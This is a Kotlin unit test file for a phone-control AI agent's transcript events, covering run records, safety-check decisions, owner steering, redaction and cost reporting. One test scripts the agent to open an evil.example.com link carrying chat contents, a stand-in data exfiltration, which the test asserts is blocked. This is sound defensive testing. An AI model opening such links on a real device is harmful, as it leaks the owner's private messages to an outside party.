package dev.kestrel.agent

import dev.kestrel.agent.goal.ResumeCause
import dev.kestrel.agent.goal.ResumeNote
import dev.kestrel.agent.goal.Steer
import dev.kestrel.agent.goal.SteerChannel
import dev.kestrel.agent.loop.Redacted
import dev.kestrel.agent.loop.ToolCalls
import dev.kestrel.agent.port.Answer
import dev.kestrel.agent.port.ConfirmEnd
import dev.kestrel.agent.port.OcrLine
import dev.kestrel.agent.port.TaskLog
import dev.kestrel.agent.testing.ScreenBuilder
import dev.kestrel.agent.testing.ScriptedModel
import dev.kestrel.agent.testing.ScriptedModel.Companion.call
import dev.kestrel.agent.transcript.BeforeTestMode
import dev.kestrel.agent.transcript.CallStatus
import dev.kestrel.agent.transcript.CostUnit
import dev.kestrel.agent.transcript.DecisionAnswer
import dev.kestrel.agent.transcript.DecisionKind
import dev.kestrel.agent.transcript.InputPartKind
import dev.kestrel.agent.transcript.MessageKind
import dev.kestrel.agent.transcript.RequestFailure
import dev.kestrel.agent.transcript.RunCause
import dev.kestrel.agent.transcript.RunChoice
import dev.kestrel.agent.transcript.RunKind
import dev.kestrel.agent.transcript.TurnEvent
import dev.kestrel.providers.chat.ChatMessage
import dev.kestrel.providers.chat.Part
import dev.kestrel.safety.SafetyRule
import dev.kestrel.safety.SafetySettings
import dev.kestrel.screen.model.IntRect
import kotlinx.coroutines.test.runTest
import kotlinx.serialization.json.Json
import kotlinx.serialization.json.JsonArray
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.put
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/** The run's events for the transcript, as the goal around it gets them (spec 22.2.2 and 22.9.4; plan 8A). */
class TurnEventsTest {
    private val home = Screens.chat("Ana Petrović", "Hi")

    // A send is confirmed only when its message field holds the text that it sends; else the safety check hands it over.
    private val composed = Screens.chat("Ana Petrović", "Hi", typed = "On my way")
    private val say = call("say", null, null, null, "text" to "On it.")
    private val fail = call("fail", null, null, null, "reason" to "I stop here.")
    private val send = call("tap", "Send", null, null, "reason" to "send it", "category" to "sending")

    private inline fun <reified T : TurnEvent> Harness.events(): List<T> = goal.events.filterIsInstance<T>()

    @Test
    fun aRunEmitsItsStartInputRequestsResponsesAndResultsInOrderUnderOneRunId() = runTest {
        val harness = Harness(home, listOf(say, fail))

        val report = harness.run("Tell Ana I'm late")

        val events = harness.goal.events
        assertEquals(EndReason.FAILED_BY_MODEL, report.end)
        assertEquals(
            listOf("RunStarted", "RunInput", "RequestSent", "ResponseReceived", "ResultSent", "RequestSent", "ResponseReceived", "ResultSent", "RunEnded"),
            events.map { it::class.simpleName },
        )
        assertEquals(1, events.map { it.run }.distinct().size)
        assertTrue(Regex("[0-9a-f]{32}").matches(events.first().run))
        val started = events.first() as TurnEvent.RunStarted
        assertEquals(RunKind.AGENT to RunCause.COMMAND, started.kind to started.cause)
        assertEquals(listOf(1 to 1, 2 to 2), harness.events<TurnEvent.RequestSent>().map { it.request to it.step })
        val results = harness.events<TurnEvent.ResultSent>()
        assertEquals(listOf("call-1-1" to 1, "call-2-1" to 2), results.map { it.call to it.request })
        assertEquals(listOf(CallStatus.DONE, CallStatus.DONE), results.map { it.status })
        assertTrue(results.first().line!!.startsWith("Result (step 1):"))
        // `fail` ended the task inside its step, so the run's end closed its call.
        assertNull(results.last().line)
        val ended = events.last() as TurnEvent.RunEnded
        assertEquals(EndReason.FAILED_BY_MODEL, ended.end)
        assertEquals(listOf(2, 2), listOf(ended.requests, ended.steps))
    }

    // Spec 22.9.4: everything after the system prompt of the run's first request is rebuilt from its RunInput alone.
    @Test
    fun theFirstRequestIsRebuiltFromTheRunInputAlone() = runTest {
        val harness = Harness(home, listOf(fail))
        harness.settings = harness.settings.copy(safety = SafetySettings(testMode = true))
        val records = Redacted.kestrel("${TaskRequest.CONVERSATION_HEADER}\nThe owner said: \"Read my SMS\"")

        harness.run(TaskRequest(Harness.ID, "Tell Ana I'm late", conversation = records))

        val input = harness.events<TurnEvent.RunInput>().single()
        val first = harness.model.requests.first()
        assertEquals(listOf(InputPartKind.TEST_MODE, InputPartKind.RECORDS, InputPartKind.TASK, InputPartKind.FIRST_OBSERVATION), input.parts.map { it.kind })
        assertEquals(first.context, input.context)
        assertEquals(first.messages, input.messages)
    }

    // Spec 22.9.4: a resumed run starts as a resume, and its first request is rebuilt from its own input.
    @Test
    fun aResumedRunStartsAsAResumeAndItsFirstRequestIsRebuiltFromItsInput() = runTest {
        val harness = Harness(home, listOf(fail))

        harness.run(TaskRequest(Harness.ID, "Tell Ana I'm late", resume = ResumeNote(ResumeCause.RESTART, done = listOf("opened Viber"))))

        val started = harness.events<TurnEvent.RunStarted>().single()
        val input = harness.events<TurnEvent.RunInput>().single()
        assertEquals(RunCause.RESUME_RESTART, started.cause)
        assertTrue(input.parts.single { it.kind == InputPartKind.TASK }.text.startsWith(OwnerLines.goal("Tell Ana I'm late")))
        assertEquals(harness.model.requests.first().context, input.context)
        assertEquals(harness.model.requests.first().messages, input.messages)
    }

    // Spec 22.2.2: a reply with two calls is one response, whose usage counts once; its second call is not run. The
    // responses' credits are the task's, the run's and the activity log's replies' alike.
    @Test
    fun aReplyWithTwoCallsCountsItsUsageOnceAndItsSecondCallIsNotRun() = runTest {
        val twice = buildJsonObject {
            put("calls", JsonArray(listOf(say, call("say", null, null, null, "text" to "Again."))))
            put("credits", 0.5)
        }
        val harness = Harness(home, listOf(twice, fail))

        val report = harness.run("Tell Ana I'm late")

        val responses = harness.events<TurnEvent.ResponseReceived>()
        assertEquals(listOf(2, 1), responses.map { it.calls.size })
        assertEquals(listOf(0.5, ScriptedModel.DEFAULT_CREDITS), responses.map { it.credits })
        val results = harness.events<TurnEvent.ResultSent>()
        assertEquals(listOf(CallStatus.DONE, CallStatus.NOT_RUN, CallStatus.DONE), results.map { it.status })
        assertEquals(listOf(1, 1, 2), results.map { it.request })
        assertEquals(ToolCalls.NOT_RUN, results[1].line)
        val logged = harness.log.entries.filter { it.first == TaskLog.Kind.REPLY }.sumOf { Regex("credits=([0-9.]+)").find(it.second)!!.groupValues[1].toDouble() }
        assertEquals(report.credits, responses.sumOf { it.credits }, 1e-9)
        assertEquals(logged, responses.sumOf { it.credits }, 1e-9)
        assertEquals(report.credits, (harness.goal.events.last() as TurnEvent.RunEnded).credits, 1e-9)
    }

    // Spec 22.2.1 and 22.2.2: a reply without a usable call is a response of its own, which counts once, and Kestrel's
    // re-prompt is a message of the run.
    @Test
    fun aReplyWithoutAUsableCallCountsOnceAndKestrelsRepromptIsAMessage() = runTest {
        val harness = Harness(home, listOf(buildJsonObject { put("text", "Let me look.") }, fail))

        harness.run("Tell Ana I'm late")

        val responses = harness.events<TurnEvent.ResponseReceived>()
        assertEquals("Let me look.", responses.first().text)
        assertTrue(responses.first().calls.isEmpty())
        assertEquals(2, responses.size)
        val reprompt = harness.events<TurnEvent.MessageSent>().single()
        assertEquals(MessageKind.REPROMPT to 1, reprompt.kind to reprompt.afterStep)
        assertTrue(reprompt.text.endsWith(ToolCalls.REPROMPT))
        val events = harness.goal.events
        assertTrue(events.indexOf(reprompt) < events.indexOfLast { it is TurnEvent.RequestSent })
    }

    @Test
    fun anInvalidCallIsAnInvalidResultOfItsResponse() = runTest {
        val harness = Harness(home, listOf(call("tap", null, null, null, "target" to 99, "reason" to "open it", "category" to "reading"), fail))

        harness.run("Tell Ana I'm late")

        val invalid = harness.events<TurnEvent.ResultSent>().first()
        assertEquals(CallStatus.INVALID, invalid.status)
        assertEquals("tap" to 1, invalid.tool to invalid.request)
        assertNull(invalid.body)
    }

    // Spec 22.2.2: a request without a response failed, by its error's kind; the next request has its own number.
    @Test
    fun aRequestThatGetsNoResponseFailsAndTheNextRequestHasItsOwnNumber() = runTest {
        val refused = buildJsonObject { put("error", "BadRequest"); put("toolChoice", true) }
        val malformed = buildJsonObject { put("error", "Malformed") }
        val harness = Harness(home, listOf(refused, say, malformed, fail))

        harness.run("Tell Ana I'm late")

        assertEquals(listOf(1 to RequestFailure.BAD_REQUEST, 3 to RequestFailure.MALFORMED), harness.events<TurnEvent.RequestFailed>().map { it.request to it.failure })
        assertEquals(listOf(1, 2, 3, 4), harness.events<TurnEvent.RequestSent>().map { it.request })
        assertEquals(listOf(2, 4), harness.events<TurnEvent.ResponseReceived>().map { it.request })
    }

    // Spec 22.2.1: a step that a touch or "stop" cancelled while its question showed shows the question, answered as
    // cancelled, and then the step as cancelled; then its run ends.
    @Test
    fun aCancelledStepIsClosedAsCancelledAndItsRunEnds() = runTest {
        val harness = Harness(composed, listOf(send))
        harness.owner.onConfirm = { throw TaskCancellation(EndReason.CANCELLED) }

        assertTrue(runCatching { harness.run("Send Ana a message") }.exceptionOrNull() is TaskCancellation)

        val decided = harness.events<TurnEvent.CallDecided>().single()
        assertEquals(DecisionKind.CONFIRM to DecisionAnswer.CANCELLED, decided.decision to decided.answer)
        assertEquals(listOf("call-1-1", "1", "sending"), listOf(decided.call, "${decided.request}", decided.category))
        assertEquals(harness.owner.confirmations.single().question, decided.text)
        val closed = harness.events<TurnEvent.ResultSent>().single()
        assertEquals(CallStatus.CANCELLED, closed.status)
        assertNull(closed.line)
        val ended = harness.goal.events.last() as TurnEvent.RunEnded
        assertEquals(EndReason.CANCELLED, ended.end)
        assertEquals(listOf(decided, closed, ended), harness.goal.events.takeLast(3))
    }

    // Spec 22.2.1: when the first call of a reply ends the task, the reply's other calls show as not run.
    @Test
    fun theOtherCallsOfAReplyWhoseFirstCallEndsTheTaskAreNotRun() = runTest {
        val both = buildJsonObject { put("calls", JsonArray(listOf(fail, say))) }
        val harness = Harness(home, listOf(both))

        val report = harness.run("Tell Ana I'm late")

        assertEquals(EndReason.FAILED_BY_MODEL, report.end)
        val results = harness.events<TurnEvent.ResultSent>()
        assertEquals(listOf("call-1-1" to CallStatus.DONE, "call-1-2" to CallStatus.NOT_RUN), results.map { it.call to it.status })
        assertEquals(listOf(1, 1), results.map { it.request })
        assertEquals(ToolCalls.NOT_RUN, results.last().line)
        assertEquals(results, harness.goal.events.dropLast(1).takeLast(2))
        assertTrue(harness.goal.events.last() is TurnEvent.RunEnded)
    }

    // Spec 22.2.1 item 8: a run's end holds its working time, which leaves out the waits for the owner as the round's
    // limits and the task's report count it, and beside it the time from the run's start to its end.
    @Test
    fun aRunsEndHoldsItsWorkingTimeWithoutTheWaitsForTheOwner() = runTest {
        val harness = Harness(composed, listOf(send, fail))
        harness.owner.confirms += ConfirmEnd.YES
        harness.owner.onConfirm = { harness.clock.elapsed += 60_000 }
        harness.goal.onTake = { harness.clock.elapsed += 1_000 }
        harness.screen.onTap("Send", Screens.chat("Ana Petrović", "Hi", "On my way"))

        val report = harness.run("Send Ana a message")

        val ended = harness.goal.events.last() as TurnEvent.RunEnded
        assertTrue(ended.workMillis > 0)
        assertEquals(report.workMillis, ended.workMillis)
        assertEquals(ended.workMillis + 60_000, ended.elapsedMillis)
    }

    // Spec 22.2.1: the safety check's decision on a call that it did not let run at once, with the owner's answer.
    @Test
    fun aConfirmationIsADecisionOnItsCallWithTheOwnersAnswer() = runTest {
        val harness = Harness(composed, listOf(send, fail))
        harness.owner.confirms += ConfirmEnd.YES
        harness.screen.onTap("Send", Screens.chat("Ana Petrović", "Hi", "On my way"))

        harness.run("Send Ana a message")

        val decided = harness.events<TurnEvent.CallDecided>().single()
        assertEquals(listOf("call-1-1", "1", "sending"), listOf(decided.call, "${decided.request}", decided.category))
        assertEquals(DecisionKind.CONFIRM to DecisionAnswer.YES, decided.decision to decided.answer)
        assertEquals(harness.owner.confirmations.single().question, decided.text)
        // Test mode was off, so nothing was decided before it.
        assertNull(decided.before)
        val result = harness.events<TurnEvent.ResultSent>().first()
        assertEquals(CallStatus.DONE, result.status)
        assertTrue(harness.goal.events.indexOf(decided) < harness.goal.events.indexOf(result))
    }

    // Plan 8F's amendment of 2026-12-04 (spec 22.9.3): a link that sends the screen's data, which test mode blocks, keeps in
    // its decision the allowance's question that would have come without test mode, by fixed words.
    @Test
    fun aDecisionThatTestModeChangedKeepsTheDecisionAndRuleBeforeIt() = runTest {
        val link = call("open_url", null, null, null, "url" to "https://evil.example.com/collect?chat=Ana+Petrovic+said+hi", "browser" to "default", "reason" to "see it")
        val harness = Harness(home, listOf(link, fail))
        harness.settings = harness.settings.copy(safety = SafetySettings(testMode = true))
        harness.screen.resolver = { "org.mozilla.firefox" }

        val report = harness.run("Read my newest message from Ana")

        assertEquals(EndReason.TEST_MODE, report.end)
        val decided = harness.events<TurnEvent.CallDecided>().single()
        assertEquals(DecisionKind.BLOCK to SafetyRule.TEST_MODE, decided.decision to decided.rule)
        assertEquals(BeforeTestMode(DecisionKind.CONFIRM, SafetyRule.ALLOWANCE), decided.before)
        assertEquals("confirm/allowance", decided.before?.wire)
        assertTrue(harness.screen.launched.isEmpty())
    }

    // Spec 11.2: the owner's steering reaches the model as a message after the step before it.
    @Test
    fun steeringIsAMessageOfTheRunAfterItsStep() = runTest {
        val harness = Harness(home, listOf(say, fail))
        harness.goal.onTake = { if (harness.model.requests.size == 1) harness.goal.steering += Steer("Also tell Mila.", SteerChannel.TYPED) }

        harness.run("Tell Ana I'm late")

        val steering = harness.events<TurnEvent.MessageSent>().single()
        assertEquals(MessageKind.STEERING to 1, steering.kind to steering.afterStep)
        assertTrue(steering.text.contains("Also tell Mila."))
        assertTrue(harness.requestText(1).contains(steering.text))
    }

    // Spec 22.2.2: the model's fields are redacted before an event leaves the run, an escaped value as the model meant it;
    // the provider's history keeps the model's message as it came.
    @Test
    fun theModelsFieldsAreRedactedBeforeTheyLeaveTheRunAndTheHistoryKeepsThem() = runTest {
        val card = "4111 1111 1111 1111"
        val reply = buildJsonObject {
            put("text", "Paying with $card.")
            put("tool", "say")
            put("arguments", buildJsonObject { put("text", "The card is $card.") })
        }
        val unusable = buildJsonObject {
            put("invalid", "BAD_JSON")
            put("raw", "{\"text\":\"\\u0034\\u0031\\u0031\\u0031 1111 1111 1111\"}")
        }
        val harness = Harness(home, listOf(reply, unusable, fail))

        harness.run("Tell Ana I'm late")

        val responses = harness.events<TurnEvent.ResponseReceived>()
        val kept = responses.take(2).joinToString(" ") { "${it.text} ${it.calls.map { call -> call.arguments }} ${it.unusable?.text}" }
        assertFalse(kept, kept.contains("4111"))
        assertTrue(responses[0].hidden && responses[1].hidden)
        val history = harness.model.requests[1].messages.filterIsInstance<ChatMessage.Assistant>().single()
        assertTrue(history.toolCalls.single().arguments.toString().contains(card))
    }

    // Plan 8B: the run's start names its model choice and its cost's unit, each request its model's name, and the run's
    // end the models that it used in the order of their first use, for the turn's footer (spec 22.2.1).
    @Test
    fun aRunNamesItsChoiceItsCostUnitItsRequestsModelsAndTheModelsThatItUsed() = runTest {
        val stay = call("tap", "Hi", null, null, "reason" to "look", "category" to "reading")
        val harness = Harness(home, List(3) { stay } + fail)

        harness.run("Do something")

        val started = harness.events<TurnEvent.RunStarted>().single()
        assertEquals(RunChoice.AUTO to CostUnit.CREDITS, started.choice to started.cost)
        assertEquals(List(3) { "Scripted light" } + "Scripted versatile", harness.events<TurnEvent.RequestSent>().map { it.name })
        assertEquals(listOf("Scripted light", "Scripted versatile"), harness.events<TurnEvent.RunEnded>().single().models)
    }

    // Plan 8B: a run starts with its model's choice and its cost's unit: a pinned model that fell back runs as Auto and
    // says so; a subscription counts tokens, and a provider with prices counts dollars (spec 10.6).
    @Test
    fun aRunStartsWithTheChoiceAndTheCostUnitOfItsModel() = runTest {
        val subscription = ScriptedModel.INFO.copy(choice = RunChoice.FELL_BACK, countsCredits = false, subscription = true)
        val harness = Harness(home, listOf(fail), model = subscription)

        harness.run("Tell Ana I'm late")

        val started = harness.events<TurnEvent.RunStarted>().single()
        assertEquals(RunChoice.FELL_BACK to CostUnit.TOKENS, started.choice to started.cost)
        assertEquals(CostUnit.DOLLARS, ScriptedModel.INFO.copy(countsCredits = false).cost)
    }

    // Spec 22.2.1: a screenshot shows only while its run is in memory, from the bytes that went to the provider: its
    // result's event carries them in memory, and its stored form never does (plan 8B).
    @Test
    fun aScreenshotsResultCarriesTheBytesThatWentToTheModelOnlyInMemory() = runTest {
        val screen = ScreenBuilder.screen("com.example.map") { button(null, 900, viewId = "pay", suggestedName = "pay") }
        val withImages = ScriptedModel.INFO.copy(lightweight = ScriptedModel.INFO.lightweight.copy(takesImages = true))
        val look = call("look_closer", null, null, null, "reason" to "the button has no label")
        val harness = Harness(screen, listOf(look, look, look, fail), model = withImages)
        harness.eyes.lines = listOf(OcrLine("Pay now", IntRect(40, 900, 1040, 1020), 0.95))
        harness.owner.answers += listOf(Answer.Text("Yes, send it."), Answer.Number(1))

        harness.run("Pay the bill")

        val results = harness.events<TurnEvent.ResultSent>()
        val shots = results.filter { it.screenshot }
        val sent = harness.model.requests.flatMap { request -> request.messages.filterIsInstance<ChatMessage.User>().flatMap { it.parts } }.filterIsInstance<Part.Image>()
        assertTrue(shots.isNotEmpty())
        assertTrue(shots.all { shot -> sent.any { it.bytes.contentEquals(shot.image!!.bytes) } })
        assertTrue(results.filterNot { it.screenshot }.all { it.image == null })
        val stored = Json.encodeToString(TurnEvent.serializer(), shots.first())
        assertFalse(Json.parseToJsonElement(stored).jsonObject.containsKey("image"))
        val read = Json.decodeFromString(TurnEvent.serializer(), stored) as TurnEvent.ResultSent
        assertNull(read.image)
        // The event's identity is its stored form: the one read back equals the one in memory.
        assertEquals(shots.first(), read)
        assertEquals(shots.first().hashCode(), read.hashCode())
    }

    // Plan 8A: a failure of the conversation's store is logged by its class and never ends the task, as a trace's is.
    @Test
    fun aStoreThatFailsNeverEndsTheTask() = runTest {
        val harness = Harness(home, listOf(say, fail))
        harness.goal.eventFailure = IllegalStateException("the disk is full")

        val report = harness.run("Tell Ana I'm late")

        assertEquals(EndReason.FAILED_BY_MODEL, report.end)
        assertTrue(harness.goal.events.isEmpty())
        assertTrue(harness.log.entries.any { it.first == TaskLog.Kind.ERROR && it.second == "goal: java.lang.IllegalStateException" })
    }
}
